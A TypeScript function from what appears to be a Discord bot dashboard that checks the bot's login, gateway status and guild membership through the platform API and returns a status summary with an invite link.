export async function getBotRuntimeInfo(guildId?: string) {
  const stored = storage.getSettings().bot
  const token = stored?.token || DEFAULT_BOT_TOKEN
  const auth: AuthContext = { header: `Bot ${token}`, label: 'bot', isBot: true }
  let user: any = null
  let guilds: any[] = []
  let online = false
  let inGuild: boolean | null = null

  botGateway.ensure(token).catch(() => {})
  try {
    user = await api('/users/@me', auth)
    online = !!user?.id
    const gateway = botGateway.getState()
    if (botGateway.isReady()) {
      const restList = await api('/users/@me/guilds', auth).catch(() => [])
      const restGuilds = Array.isArray(restList) ? restList : []
      guilds = gateway.guildIds.map((id) => {
        const found = restGuilds.find((g: any) => String(g.id) === id)
        return { id, name: found?.name || 'servidor', icon: found?.icon || null }
      })
    } else {
      const list = await api('/users/@me/guilds', auth).catch(() => [])
      guilds = Array.isArray(list) ? list.map((g: any) => ({ id: g.id, name: g.name, icon: g.icon })) : []
    }
  } catch {}

  if (guildId) {
    if (botGateway.isReady()) {
      inGuild = botGateway.isInGuild(guildId)
    }
    if (inGuild !== true) {
      try {
        await api(`/guilds/${guildId}`, auth)
        inGuild = true
      } catch (err: any) {
        inGuild = err?.statusCode === 403 || err?.statusCode === 404 ? false : inGuild
      }
    }
  }

  return {
    applicationId: stored?.applicationId || BOT_APPLICATION_ID,
    username: user?.username || null,
    id: user?.id || BOT_APPLICATION_ID,
    online,
    gateway: botGateway.isReady() ? 'online' : botGateway.getState().status,
    guilds,
    inGuild,
    inviteUrl: buildBotInviteUrl(guildId),
  }
}
